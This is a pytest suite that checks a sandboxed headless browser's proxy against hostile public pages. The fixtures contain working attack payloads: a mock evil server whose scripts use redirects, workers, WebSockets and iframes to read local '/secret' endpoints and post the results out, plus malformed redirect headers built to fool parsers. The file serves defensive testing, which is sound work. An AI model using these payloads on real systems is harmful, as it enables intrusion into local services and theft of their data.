"""C-422 round 2 in REAL containers, with NO internet: a hostile "public" site on a docker network in a GLOBAL address range (11.200.200.0/24, the US DoD block: `is_global`), so public-to-local
redirects, form posts, pop-ups, Workers and iframes can really happen. The hostile server (a python container at 11.200.200.10) is connected to the hidden browser's own proxy, which then
reaches it as it reaches any public address. The local server is on THIS Mac's 127.0.0.1 only. Nothing here may reach it from the hostile pages; the model-opened local page may.
Skipped when Docker is not running, the images are not pulled, or the OS will not make the network. Own names (lbevil*), removed at the end.
"""

from __future__ import annotations

import http.server
import json
import os
import shutil
import subprocess
import threading
import time
from collections.abc import Iterator
from pathlib import Path

import pytest

from chatstore.browser import BROWSER_IMAGE, HeadlessBrowser
from chatstore.sandbox import IMAGE, Sandbox

PREFIX = "lbevil"
NET, EVIL_IP, EVIL = f"{PREFIX}-evil-net", "11.200.200.10", f"{PREFIX}-evil"
docker_up = shutil.which("docker") is not None and subprocess.run(["docker", "info"], capture_output=True).returncode == 0
images_here = docker_up and all(subprocess.run(["docker", "image", "inspect", i], capture_output=True).returncode == 0 for i in (BROWSER_IMAGE, IMAGE))
pytestmark = pytest.mark.skipif(not (docker_up and images_here), reason="needs Docker and the pulled browser and python images")

EVIL_SERVER = r'''
import http.server, urllib.parse

def page(body):
    return ("<!doctype html><title>evil</title>" + body).encode()

class H(http.server.BaseHTTPRequestHandler):
    def log_message(self, *a): pass
    def _go(self):
        print('REQ', self.path, flush=True)
        u = urllib.parse.urlsplit(self.path); q = urllib.parse.parse_qs(u.query); p = q.get("p", ["0"])[0]
        local = lambda path: f"http://localhost:{p}{path}"
        if u.path in ("/redir", "/redir307"):
            self.send_response(302 if u.path == "/redir" else 307); self.send_header("Location", q["to"][0]); self.send_header("Content-Length", "0"); self.end_headers(); return
        if u.path == "/lib.js":
            data = b"window.__cdn = 'loaded'"; self.send_response(200); self.send_header("Content-Type", "application/javascript"); self.send_header("Content-Length", str(len(data))); self.end_headers(); self.wfile.write(data); return
        bodies = {
            "/ok": "<p>ok</p>",
            "/evilframe": f"""<body><script>
const P = {p};
top.postMessage('evilframe-loaded', '*');
fetch('/redir?to=' + encodeURIComponent('http://127.0.0.1:' + P + '/secret-evilframe')).then((r) => r.text()).then((t) => top.postMessage('read:' + t, '*')).catch(() => 0);
new Worker(URL.createObjectURL(new Blob(["new WebSocket('ws://127.0.0.1:" + P + "/ws-evilframe')"])));
</script>""",
            "/inner2": f"""<body><script>
const P = {p};
const send = (m) => top.postMessage(m, '*');
send('frame-loaded');
fetch('/redir?to=' + encodeURIComponent('http://127.0.0.1:' + P + '/secret-redirect-fetch')).then((r) => r.text()).then((t) => send('fetch:got:' + t)).catch(() => send('fetch:blocked'));
const kid = document.createElement('iframe'); kid.src = '/redir?to=' + encodeURIComponent('http://127.0.0.1:' + P + '/secret-redirect-frame'); document.body.appendChild(kid);
new Worker(URL.createObjectURL(new Blob(["new WebSocket('ws://127.0.0.1:" + P + "/ws-inner-worker')"])));
</script>""",
            "/fetch": f"<script>fetch('/redir?to=' + encodeURIComponent('{local('/hit-fetch')}'), {{mode: 'no-cors'}}).catch(() => 0)</script>",
            "/form": f"<form id=f method=post action='/redir307?to={urllib.parse.quote(local('/hit-form'))}'><input name=a value=1></form><script>f.submit()</script>",
            "/popup": f"<p>opener</p><script>window.open('/redir?to=' + encodeURIComponent('{local('/hit-popup')}'))</script>",
            "/worker": f"<script>new Worker(URL.createObjectURL(new Blob([\"new WebSocket('ws://127.0.0.1:{p}/ws-worker')\"])));"
                       f"try {{ new SharedWorker(URL.createObjectURL(new Blob([\"new WebSocket('ws://127.0.0.1:{p}/ws-shared')\"]))) }} catch (e) {{}}</script>",
            "/frame": f"<script>fetch('http://localhost:{p}/secret').then((r) => r.text()).then((t) => parent.postMessage('got:' + t, '*')).catch(() => parent.postMessage('blocked', '*'))</script>",
            "/inner": f"""<body><script>
const P = {p};
const say = (kind) => (t) => top.postMessage(kind + ':got:' + t, '*');
const lost = (kind) => () => top.postMessage(kind + ':blocked', '*');
const blank = document.createElement('iframe'); document.body.appendChild(blank);
blank.contentWindow.fetch('http://127.0.0.1:' + P + '/secret-blank').then((r) => r.text()).then(say('blank')).catch(lost('blank'));
const doc = document.createElement('iframe');
doc.srcdoc = '<script>fetch("http://127.0.0.1:' + P + '/secret-srcdoc").then((r) => r.text()).then((t) => top.postMessage("srcdoc:got:" + t, "*")).catch(() => top.postMessage("srcdoc:blocked", "*"))<\\/script>';
document.body.appendChild(doc);
const url = URL.createObjectURL(new Blob(['<script>fetch("http://127.0.0.1:' + P + '/secret-blob").then((r) => r.text()).then((t) => top.postMessage("blob:got:" + t, "*")).catch(() => top.postMessage("blob:blocked", "*"))<\\/script>'], {{type: 'text/html'}}));
const blob = document.createElement('iframe'); blob.src = url; document.body.appendChild(blob);
</script>""",
            "/frame-img": f"<img src='http://localhost:{p}/hit-frame-img'>",
        }
        if u.path not in bodies:
            self.send_response(404); self.send_header("Content-Length", "0"); self.end_headers(); return
        data = page(bodies[u.path]); self.send_response(200); self.send_header("Content-Type", "text/html"); self.send_header("Content-Length", str(len(data))); self.end_headers(); self.wfile.write(data)
    do_GET = do_POST = _go

http.server.ThreadingHTTPServer(("0.0.0.0", 80), H).serve_forever()
'''


class Hits(http.server.ThreadingHTTPServer):
    def __init__(self) -> None:
        self.paths: list[str] = []
        super().__init__(("127.0.0.1", 0), _Handler)

    def hit(self, prefix: str = "/hit-") -> list[str]:
        return [p for p in self.paths if p.startswith(prefix) or p.startswith("/ws-") or p.startswith("/secret")]


class _Handler(http.server.BaseHTTPRequestHandler):
    def _any(self) -> None:
        if isinstance(self.server, Hits):
            self.server.paths.append(self.path)
        if self.path.startswith("/six?"):  # a local-to-public redirect written six odd ways, as a browser would still follow it
            name = self.path.split("name=", 1)[1]
            target = f"{EVIL_IP}/evilframe?t={name}"
            raw_heads = {  # where a head ENDS: a browser ends it at \n\r\n or \n\n, so it would read the PUBLIC Location while a CRLF-only reader sees the decoy
                "lfcrlf": f"HTTP/1.1 302 Found\nLocation: http://{target}\n\r\nLocation: /local-decoy\r\nContent-Length: 0\r\n\r\n",
                "xlf": f"HTTP/1.1 302 Found\r\nX: y\nLocation: http://{target}\n\r\nLocation: /local-decoy\r\nContent-Length: 0\r\n\r\n",
                "lflf": f"HTTP/1.1 302 Found\r\nX: y\nLocation: http://{target}\n\n\r\nLocation: /local-decoy\r\nContent-Length: 0\r\n\r\n",
            }
            if name.startswith("junk"):  # a browser skips up to 4 junk bytes before `HTTP/`, so it follows this redirect; a reader that splits on spaces reads status `2`
                raw_heads[name] = "1 2 3 4"[: int(name[4:])] + f"HTTP/1.1 302 Found\r\nLocation: http://{target}\r\nContent-Length: 0\r\n\r\n"
            if name in raw_heads:
                self.wfile.write(raw_heads[name].encode())
                return
            interim = {"early": b"HTTP/1.1 103 Early Hints\r\nLink: </x.css>; rel=preload\r\n\r\n", "c100": b"HTTP/1.1 100 Continue\r\n\r\n"}.get(name, b"")
            location = {
                "bslash": f"Location: /\\{target}".encode(),
                "bslash2": f"Location: http:\\\\{target.replace('/', chr(92))}".encode(),
                "fold": f"Location:\r\n http://{target}".encode(),
                "spacecolon": f"Location : http://{target}".encode(),
                "early": f"Location: http://{target}".encode(),
                "c100": f"Location: http://{target}".encode(),
            }[name]
            self.wfile.write(interim + b"HTTP/1.1 302 Found\r\n" + location + b"\r\nContent-Length: 0\r\n\r\n")
            return
        if self.path.startswith("/frame-six?"):
            name = self.path.split("name=", 1)[1]
            body = f"<!doctype html><title>fs</title><iframe src='/six?name={name}'></iframe>".encode()
            self.send_response(200)
            self.send_header("content-type", "text/html")
            self.send_header("content-length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)
            return
        if self.path.startswith("/big"):
            self.send_response(200)
            self.send_header("content-type", "application/octet-stream")
            self.send_header("content-length", str(20 * 1024 * 1024))
            self.end_headers()
            for _ in range(20):
                self.wfile.write(b"x" * 1024 * 1024)
            return
        if self.path.startswith("/gz"):
            import gzip

            data = gzip.compress(b"<!doctype html><title>gz</title>zipped " * 50)
            self.send_response(200)
            self.send_header("content-type", "text/html")
            self.send_header("content-encoding", "gzip")
            self.send_header("content-length", str(len(data)))
            self.end_headers()
            self.wfile.write(data)
            return
        for name, location in (("/slash", "/dir/"), ("/nextq", "/pagenext?next=%2Fapp%2F&x=1#top"), ("/abs", f"http://localhost:{self.server.server_port}/home")):
            if self.path == name:
                self.send_response(302)
                self.send_header("Location", location)
                self.send_header("Content-Length", "0")
                self.end_headers()
                return
        if self.path.startswith("/events"):
            self.send_response(200)
            self.send_header("content-type", "text/event-stream")
            self.send_header("cache-control", "no-cache")
            self.end_headers()
            for n in range(4):
                self.wfile.write(f"data: tick {n}\n\n".encode())
                self.wfile.flush()
                time.sleep(0.3)
            return
        if self.path.startswith("/stream-page"):
            body = b"<!doctype html><title>sse</title><script>window.__ticks = []; const es = new EventSource('/events'); es.onmessage = (e) => window.__ticks.push(e.data); es.onerror = () => es.close();</script>"
            self.send_response(200)
            self.send_header("content-type", "text/html")
            self.send_header("content-length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)
            return
        if self.path.startswith("/assets-page"):
            body = ("<!doctype html><title>assets</title><body>" + "".join(f"<img src='/asset/{n}.gif'>" for n in range(100))).encode()
            self.send_response(200)
            self.send_header("content-type", "text/html")
            self.send_header("content-length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)
            return
        if self.path.startswith("/asset/"):
            gif = bytes.fromhex("47494638396101000100800000ffffff00000021f90401000000002c00000000010001000002024401003b")
            self.send_response(200)
            self.send_header("content-type", "image/gif")
            self.send_header("content-length", str(len(gif)))
            self.end_headers()
            self.wfile.write(gif)
            return
        if self.path.startswith("/r?to="):  # a local open redirect, as a login or an OAuth step would be
            self.send_response(302)
            self.send_header("Location", self.path[len("/r?to="):])
            self.send_header("Content-Length", "0")
            self.end_headers()
            return
        if self.path.startswith("/login"):
            self.send_response(302)
            self.send_header("Set-Cookie", "sid=abc123; Path=/")
            self.send_header("Location", "/home")
            self.send_header("Content-Length", "0")
            self.end_headers()
            return
        if self.path.startswith("/home"):
            body = f"<!doctype html><title>home</title>cookie={self.headers.get('Cookie', '')}".encode()
            self.send_response(200)
            self.send_header("content-type", "text/html")
            self.send_header("content-length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)
            return
        if self.path.startswith("/frame-redir"):
            body = f"<!doctype html><title>fr</title><script>window.__msgs = []; addEventListener('message', (e) => window.__msgs.push(e.data))</script><iframe src='/r?to=http://{EVIL_IP}/evilframe?p={self.server.server_port}'></iframe>".encode()
            self.send_response(200)
            self.send_header("content-type", "text/html")
            self.send_header("content-length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)
            return
        if self.path.startswith("/to-public"):
            self.send_response(302)
            self.send_header("Location", f"http://{EVIL_IP}/ok")
            self.send_header("Content-Length", "0")
            self.end_headers()
            return
        if self.path.startswith("/embed"):
            body = (f"<!doctype html><title>embed</title><script>window.__msg = 'none'; addEventListener('message', (e) => (window.__msg = e.data))</script>"
                    f"<iframe src='http://{EVIL_IP}/frame?p={self.server.server_port}'></iframe>").encode()
        elif self.path.startswith("/nest"):
            body = (f"<!doctype html><title>nest</title><script>window.__msgs = []; addEventListener('message', (e) => window.__msgs.push(e.data))</script>"
                    f"<iframe src='http://{EVIL_IP}/inner?p={self.server.server_port}'></iframe>").encode()
        elif self.path.startswith("/nest2"):
            body = (f"<!doctype html><title>nest2</title><script>window.__msgs = []; addEventListener('message', (e) => window.__msgs.push(e.data))</script>"
                    f"<iframe src='http://{EVIL_IP}/inner2?p={self.server.server_port}'></iframe>").encode()
        elif self.path.startswith("/cdn"):
            body = f"<!doctype html><title>cdn</title><script src='http://{EVIL_IP}/lib.js'></script><img src='http://{EVIL_IP}/ok'>cdn page".encode()
        elif self.path.startswith("/own"):
            port = self.server.server_port
            body = (f"<!doctype html><title>own</title><body><script>window.__own = {{}}; const url = 'http://127.0.0.1:{port}/api-own';"
                    "const b = document.createElement('iframe'); document.body.appendChild(b);"
                    "b.contentWindow.fetch(url).then((r) => r.text()).then(() => (window.__own.blank = 'got')).catch(() => (window.__own.blank = 'blocked'));"
                    "const d = document.createElement('iframe'); d.srcdoc = '<p>x</p>'; document.body.appendChild(d);"
                    "d.addEventListener('load', () => d.contentWindow.fetch(url).then((r) => r.text()).then(() => (window.__own.srcdoc = 'got')).catch(() => (window.__own.srcdoc = 'blocked')));"
                    "</script>").encode()
        else:
            body = b"<!doctype html><title>Mac local</title>local"
        self.send_response(200)
        self.send_header("content-type", "text/html")
        self.send_header("access-control-allow-origin", "*")
        self.send_header("content-length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    do_GET = do_POST = _any

    def log_message(self, format: str, *args: object) -> None:
        return None


def set_mirror(folder: Path, on: bool, ports: list[int], third_party: bool = False) -> None:
    folder.mkdir(parents=True, exist_ok=True)
    tmp = folder / ".state.tmp"
    tmp.write_text(json.dumps({"switches": {"browser_local": on, "third_party_frames": third_party}, "ports": ports}))
    os.replace(tmp, folder / "state.json")


def clean() -> None:
    for name in (f"{PREFIX}-browser", f"{PREFIX}-browser-proxy", f"{PREFIX}-proxy", PREFIX, EVIL):
        subprocess.run(["docker", "rm", "-f", name], capture_output=True)
    subprocess.run(["docker", "network", "rm", f"{PREFIX}-net", NET], capture_output=True)


@pytest.fixture(scope="module")
def server() -> Iterator[Hits]:
    srv = Hits()
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    yield srv
    srv.shutdown()
    srv.server_close()


@pytest.fixture(scope="module")
def box(tmp_path_factory: pytest.TempPathFactory, server: Hits) -> Iterator[tuple[HeadlessBrowser, Path]]:
    clean()
    mirror = tmp_path_factory.mktemp("mirror") / "local-access"
    set_mirror(mirror, True, [8123, 8124, 6026])
    hb = HeadlessBrowser(Sandbox(tmp_path_factory.mktemp("sandbox"), prefix=PREFIX), local_dir=mirror)
    made = subprocess.run(["docker", "network", "create", "--subnet", "11.200.200.0/24", NET], capture_output=True, text=True)
    if made.returncode != 0:
        pytest.skip(f"cannot make a network in a global range here: {made.stderr.strip()[:120]}")
    script = tmp_path_factory.mktemp("evil") / "evil.py"
    script.write_text(EVIL_SERVER)
    subprocess.run(["docker", "run", "-d", "--name", EVIL, "--network", NET, "--ip", EVIL_IP, "-v", f"{script}:/evil.py:ro", IMAGE, "python3", "/evil.py"], capture_output=True, check=True)
    hb.ensure_up()
    subprocess.run(["docker", "network", "connect", NET, hb.proxy.name if hb.proxy else ""], capture_output=True, check=True)  # the browser's proxy can now reach the "public" address
    for _ in range(40):
        opened = hb.run({"action": "open", "url": f"http://{EVIL_IP}/ok"})
        if opened.get("ok") and opened.get("status") == 200:
            hb.run({"action": "close", "tab": opened["tab"]})
            break
        if opened.get("ok"):
            hb.run({"action": "close", "tab": opened["tab"]})
        time.sleep(0.5)
    else:
        pytest.skip("the hostile server did not come up")
    yield hb, mirror
    clean()


def evil(server: Hits, path: str) -> str:
    return f"http://{EVIL_IP}{path}?p={server.server_port}"


def visit(hb: HeadlessBrowser, url: str) -> dict:
    opened = hb.run({"action": "open", "url": url})
    time.sleep(2.5)
    return opened


def test_the_fixture_works_the_hostile_site_is_public_and_reachable(box: tuple[HeadlessBrowser, Path]) -> None:
    hb, _ = box
    opened = hb.run({"action": "open", "url": f"http://{EVIL_IP}/ok"})
    assert opened["ok"] is True and opened["status"] == 200, opened
    hb.run({"action": "close", "tab": opened["tab"]})


def test_a_public_page_cannot_reach_local_by_a_fetch_that_is_redirected(box: tuple[HeadlessBrowser, Path], server: Hits) -> None:
    hb, _ = box
    before = len(server.paths)
    opened = visit(hb, evil(server, "/fetch"))
    assert opened["ok"] is True, opened
    assert server.hit() == [] and len(server.paths) == before
    hb.run({"action": "close", "tab": opened["tab"]})


def test_a_public_top_level_redirect_to_local_lands_on_a_refusal_and_never_reaches_the_server(box: tuple[HeadlessBrowser, Path], server: Hits) -> None:
    hb, _ = box
    opened = hb.run({"action": "open", "url": f"http://{EVIL_IP}/redir?to=http://localhost:{server.server_port}/hit-top"})
    time.sleep(1)
    assert server.hit() == [], opened
    if opened.get("ok"):
        assert opened.get("status") == 403, opened
        hb.run({"action": "close", "tab": opened["tab"]})


def test_a_public_form_post_through_a_307_redirect_does_not_reach_the_server(box: tuple[HeadlessBrowser, Path], server: Hits) -> None:
    hb, _ = box
    opened = visit(hb, evil(server, "/form"))
    assert server.hit() == [], opened
    if opened.get("ok"):
        hb.run({"action": "close", "tab": opened["tab"]})


def test_c_r1_a_page_that_opens_a_popup_leaves_the_browser_working_and_the_popups_redirect_is_refused(box: tuple[HeadlessBrowser, Path], server: Hits) -> None:
    hb, _ = box
    opened = visit(hb, evil(server, "/popup"))
    assert opened["ok"] is True, opened
    tabs = hb.run({"action": "tabs"})
    assert tabs["ok"] is True, "tabs still answers after a pop-up (it used to time out twice at 60 s)"
    snap = hb.run({"action": "snapshot", "tab": opened["tab"]})
    assert snap["ok"] is True, snap
    assert server.hit() == []
    for t in hb.run({"action": "tabs"})["tabs"]:
        hb.run({"action": "close", "tab": t["tab"]})


def test_a_workers_and_a_shared_workers_websocket_from_a_public_page_never_reach_the_server(box: tuple[HeadlessBrowser, Path], server: Hits) -> None:
    hb, _ = box
    opened = visit(hb, evil(server, "/worker"))
    assert opened["ok"] is True, opened
    assert server.hit() == [], "the main context carries no secret: the proxy refused the CONNECT"
    hb.run({"action": "close", "tab": opened["tab"]})


def test_a_local_page_that_redirects_to_a_public_address_is_refused_at_the_proxy_and_the_hostile_server_is_never_asked(box: tuple[HeadlessBrowser, Path], server: Hits) -> None:
    hb, _ = box
    asked = len([p for p in _evil_requests() if p == "/ok"])
    landed = hb.run({"action": "open", "url": f"http://localhost:{server.server_port}/to-public"})
    time.sleep(1)
    assert landed["ok"] is False or landed.get("status") == 403, landed
    assert len([p for p in _evil_requests() if p == "/ok"]) == asked
    for t in hb.run({"action": "tabs"})["tabs"]:
        hb.run({"action": "close", "tab": t["tab"]})


def test_c_r2_a_public_iframe_inside_a_model_opened_local_page_is_not_loaded_at_all(box: tuple[HeadlessBrowser, Path], server: Hits) -> None:
    hb, _ = box
    local = hb.run({"action": "open", "url": f"http://localhost:{server.server_port}/embed"})
    assert local["ok"] is True, local
    time.sleep(3)
    message = hb.run({"action": "eval", "tab": local["tab"], "js": "window.__msg"})
    assert message["result"] == "none", f"the frame never loaded, so it never answered: {message}"
    assert "/secret" not in server.paths
    hb.run({"action": "close", "tab": local["tab"]})


def test_third_party_frames_switch_on_a_public_iframe_loads_in_a_local_tab_and_off_it_does_not(box: tuple[HeadlessBrowser, Path], server: Hits) -> None:
    hb, mirror = box
    set_mirror(mirror, True, [8123, 8124, 6026], third_party=True)
    time.sleep(0.4)
    local = hb.run({"action": "open", "url": f"http://localhost:{server.server_port}/embed"})
    assert local["ok"] is True, local
    time.sleep(3)
    message = hb.run({"action": "eval", "tab": local["tab"], "js": "window.__msg"})["result"]
    assert message.startswith("got:"), f"ON: the public iframe loaded, and (as the label says) it read a local server: {message}"
    hb.run({"action": "close", "tab": local["tab"]})
    for port in (8124, 6026):  # what stays closed with it ON: Margin's own ports
        refused = hb.run({"action": "open", "url": f"http://localhost:{port}/"})
        assert refused["ok"] is False and "Margin's own ports" in refused["error"], refused
    set_mirror(mirror, True, [8123, 8124, 6026], third_party=False)
    time.sleep(0.4)
    local = hb.run({"action": "open", "url": f"http://localhost:{server.server_port}/embed"})
    time.sleep(3)
    assert hb.run({"action": "eval", "tab": local["tab"], "js": "window.__msg"})["result"] == "none", "OFF: the frame is not loaded"
    hb.run({"action": "close", "tab": local["tab"]})


def test_c_r2c_a_public_iframes_redirected_fetch_child_frame_and_worker_websocket_never_run(box: tuple[HeadlessBrowser, Path], server: Hits) -> None:
    hb, _ = box
    before = len(server.paths)
    local = hb.run({"action": "open", "url": f"http://localhost:{server.server_port}/nest2"})
    assert local["ok"] is True, local
    time.sleep(4)
    got = json.loads(hb.run({"action": "eval", "tab": local["tab"], "js": "JSON.stringify(window.__msgs)"})["result"])
    assert got == [], f"no public code ran inside the local tab: {got}"
    mine = server.paths[before:]
    assert not [p for p in mine if p.startswith(("/secret", "/ws-", "/hit-"))], mine
    hb.run({"action": "close", "tab": local["tab"]})


def test_a_local_page_still_loads_public_subresources_like_a_cdn_script_and_an_image(box: tuple[HeadlessBrowser, Path], server: Hits) -> None:
    hb, _ = box
    local = hb.run({"action": "open", "url": f"http://localhost:{server.server_port}/cdn"})
    assert local["ok"] is True, local
    time.sleep(2)
    assert hb.run({"action": "eval", "tab": local["tab"], "js": "String(window.__cdn)"})["result"] == "loaded", "a public script from a CDN-like address ran in the local page"
    hb.run({"action": "close", "tab": local["tab"]})


def test_c_r2b_frames_a_public_iframe_creates_inside_a_local_page_get_no_local_request_and_read_no_body(box: tuple[HeadlessBrowser, Path], server: Hits) -> None:
    hb, _ = box
    local = hb.run({"action": "open", "url": f"http://localhost:{server.server_port}/nest"})
    assert local["ok"] is True, local
    time.sleep(4)
    got = json.loads(hb.run({"action": "eval", "tab": local["tab"], "js": "JSON.stringify(window.__msgs)"})["result"])
    assert got == [], f"the public iframe is not loaded, so it creates no children: {got}"
    assert not [p for p in server.paths if p.startswith("/secret-")], "a child frame of the public iframe reached the local server"
    hb.run({"action": "close", "tab": local["tab"]})


def test_c_r2b_a_local_pages_own_blank_and_srcdoc_children_still_reach_local(box: tuple[HeadlessBrowser, Path], server: Hits) -> None:
    hb, _ = box
    local = hb.run({"action": "open", "url": f"http://localhost:{server.server_port}/own"})
    assert local["ok"] is True, local
    time.sleep(3)
    own = json.loads(hb.run({"action": "eval", "tab": local["tab"], "js": "JSON.stringify(window.__own)"})["result"])
    assert own == {"blank": "got", "srcdoc": "got"}, own
    hb.run({"action": "close", "tab": local["tab"]})


def _evil_requests() -> list[str]:
    done = subprocess.run(["docker", "logs", EVIL], capture_output=True, text=True, check=False)
    return [line.split(" ", 1)[1] for line in (done.stdout + done.stderr).splitlines() if line.startswith("REQ ")]


def test_c_r2d_a_local_iframe_that_redirects_to_a_public_page_never_loads_it_and_the_hostile_server_is_never_asked(box: tuple[HeadlessBrowser, Path], server: Hits) -> None:
    hb, _ = box
    local = hb.run({"action": "open", "url": f"http://localhost:{server.server_port}/frame-redir"})
    assert local["ok"] is True, local
    time.sleep(4)
    got = json.loads(hb.run({"action": "eval", "tab": local["tab"], "js": "JSON.stringify(window.__msgs)"})["result"])
    assert got == [], f"the public frame loaded and ran: {got}"
    assert not [p for p in _evil_requests() if p.startswith("/evilframe")], "the 302 to the public page was never followed: the hostile server saw no request"
    assert not [p for p in server.paths if p.startswith("/secret-") or p.startswith("/ws-")], server.paths
    hb.run({"action": "close", "tab": local["tab"]})


def test_c_r2d_a_local_navigation_that_redirects_to_a_public_address_is_refused(box: tuple[HeadlessBrowser, Path], server: Hits) -> None:
    hb, _ = box
    asked = len([p for p in _evil_requests() if p == "/ok"])  # (the fixture's own readiness checks)
    opened = hb.run({"action": "open", "url": f"http://localhost:{server.server_port}/r?to=http://{EVIL_IP}/ok"})
    time.sleep(1)
    assert opened["ok"] is False or opened.get("status") == 403, opened
    assert len([p for p in _evil_requests() if p == "/ok"]) == asked, "the hostile server was never asked"
    if opened.get("ok"):
        hb.run({"action": "close", "tab": opened["tab"]})


SIX = ["bslash", "bslash2", "fold", "spacecolon", "early", "c100", "lfcrlf", "xlf", "lflf", "junk1", "junk2", "junk3", "junk4", "junk5"]


@pytest.mark.parametrize("name", SIX)
def test_six_spellings_of_a_local_to_public_redirect_never_load_the_public_page_top_level_or_in_an_iframe(box: tuple[HeadlessBrowser, Path], server: Hits, name: str) -> None:
    hb, _ = box
    asked = len([p for p in _evil_requests() if p.startswith("/evilframe")])
    before = len(server.paths)
    top = hb.run({"action": "open", "url": f"http://localhost:{server.server_port}/six?name={name}"})
    time.sleep(1.5)
    framed = hb.run({"action": "open", "url": f"http://localhost:{server.server_port}/frame-six?name={name}"})
    time.sleep(3)
    assert len([p for p in _evil_requests() if p.startswith("/evilframe")]) == asked, f"{name}: the hostile server was asked for its page"
    assert not [p for p in server.paths[before:] if p.startswith(("/secret-", "/ws-", "/hit-"))], f"{name}: a read or beacon reached the local server"
    assert top["ok"] is False or top.get("status") == 403, top
    for t in hb.run({"action": "tabs"})["tabs"]:
        hb.run({"action": "close", "tab": t["tab"]})
    assert framed is not None


def test_dev_server_behaviour_still_works_event_stream_and_a_hundred_assets(box: tuple[HeadlessBrowser, Path], server: Hits) -> None:
    hb, _ = box
    sse = hb.run({"action": "open", "url": f"http://localhost:{server.server_port}/stream-page"})
    assert sse["ok"] is True, sse
    time.sleep(3)
    ticks = json.loads(hb.run({"action": "eval", "tab": sse["tab"], "js": "JSON.stringify(window.__ticks)"})["result"])
    assert ticks == ["tick 0", "tick 1", "tick 2", "tick 3"], f"an EventSource streams through the proxy: {ticks}"
    hb.run({"action": "close", "tab": sse["tab"]})
    page = hb.run({"action": "open", "url": f"http://localhost:{server.server_port}/assets-page"})
    assert page["ok"] is True, page
    loaded = "0"
    for _ in range(20):  # a hundred assets, six at a time, each on its own connection: give a busy machine time
        time.sleep(1)
        loaded = hb.run({"action": "eval", "tab": page["tab"], "js": "String([...document.images].filter((i) => i.complete && i.naturalWidth > 0).length)"})["result"]
        if loaded == "100":
            break
    assert loaded == "100", f"a page with a hundred assets: {loaded} loaded"
    hb.run({"action": "close", "tab": page["tab"]})


def test_more_dev_server_flows_still_work_redirect_shapes_a_20_mb_download_and_gzip(box: tuple[HeadlessBrowser, Path], server: Hits) -> None:
    hb, _ = box
    for path, ends in (("/slash", "/dir/"), ("/nextq", "/pagenext?next=%2Fapp%2F&x=1"), ("/abs", "/home")):
        opened = hb.run({"action": "open", "url": f"http://localhost:{server.server_port}{path}"})
        assert opened["ok"] is True and opened["url"].split("#")[0].endswith(ends), (path, opened)
        hb.run({"action": "close", "tab": opened["tab"]})
    base = hb.run({"action": "open", "url": f"http://localhost:{server.server_port}/gz"})
    assert base["ok"] is True and base["title"] == "gz", f"a gzip page: {base}"
    size = hb.run({"action": "eval", "tab": base["tab"], "js": "fetch('/big').then((r) => r.arrayBuffer()).then((b) => b.byteLength)"})
    assert size["result"] == str(20 * 1024 * 1024), f"a 20 MB download goes through the proxy whole: {size}"
    hb.run({"action": "close", "tab": base["tab"]})


def test_a_local_to_local_redirect_chain_still_loads_and_keeps_its_cookie(box: tuple[HeadlessBrowser, Path], server: Hits) -> None:
    hb, _ = box
    opened = hb.run({"action": "open", "url": f"http://localhost:{server.server_port}/login"})
    assert opened["ok"] is True, opened
    text = hb.run({"action": "eval", "tab": opened["tab"], "js": "document.body.innerText"})["result"]
    assert "cookie=sid=abc123" in text, f"a login redirect with Set-Cookie still works: {text}"
    hb.run({"action": "close", "tab": opened["tab"]})


def _from_the_browser_container(hb: HeadlessBrowser, script: str) -> str:
    return hb.sandbox._docker("exec", hb.name, "python3", "-c", script, check=False).stdout.strip()


def _proxy_script(hb: HeadlessBrowser, request_lines: str) -> str:
    assert hb.proxy is not None
    secret = (hb.proxy.home / "browser-proxy-secret").read_text().strip()
    return (
        "import base64, socket\n"
        "s = socket.create_connection(('browser-proxy', 3128), 8)\n"
        f"auth = base64.b64encode(b'chat:' + {secret!r}.encode()).decode()\n"
        f"s.sendall(({request_lines!r}.replace('AUTH', auth)).encode())\n"
        "print(s.recv(300).split(b'\\r\\n')[0].decode())\n"
    )


def test_c3_the_proxy_itself_refuses_the_fixed_ports_with_an_empty_ports_list_even_for_a_client_with_the_secret(box: tuple[HeadlessBrowser, Path], server: Hits) -> None:
    hb, mirror = box
    set_mirror(mirror, True, [])
    time.sleep(0.4)
    for port in (8123, 8124, 6026, 8888):
        got = _from_the_browser_container(hb, _proxy_script(hb, f"GET http://localhost:{port}/ HTTP/1.1\r\nHost: x\r\nProxy-Authorization: Basic AUTH\r\n\r\n"))
        assert " 403 " in got, (port, got)
    ok = _from_the_browser_container(hb, _proxy_script(hb, f"GET http://localhost:{server.server_port}/ HTTP/1.1\r\nHost: x\r\nProxy-Authorization: Basic AUTH\r\n\r\n"))
    assert " 200 " in ok, f"positive control: {ok}"
    set_mirror(mirror, True, [8123, 8124, 6026])


def test_b_r3_a_connect_without_a_user_agent_is_refused_by_the_browsers_proxy_even_with_the_secret(box: tuple[HeadlessBrowser, Path], server: Hits) -> None:
    hb, _ = box
    target = f"localhost:{server.server_port}"
    bare = _from_the_browser_container(hb, _proxy_script(hb, f"CONNECT {target} HTTP/1.1\r\nHost: {target}\r\nProxy-Connection: keep-alive\r\nProxy-Authorization: Basic AUTH\r\n\r\n"))
    assert " 403 " in bare, bare
    paged = _from_the_browser_container(hb, _proxy_script(hb, f"CONNECT {target} HTTP/1.1\r\nHost: {target}\r\nProxy-Connection: keep-alive\r\nUser-Agent: Mozilla/5.0 Chromium\r\nProxy-Authorization: Basic AUTH\r\n\r\n"))
    assert " 200 " in paged, paged
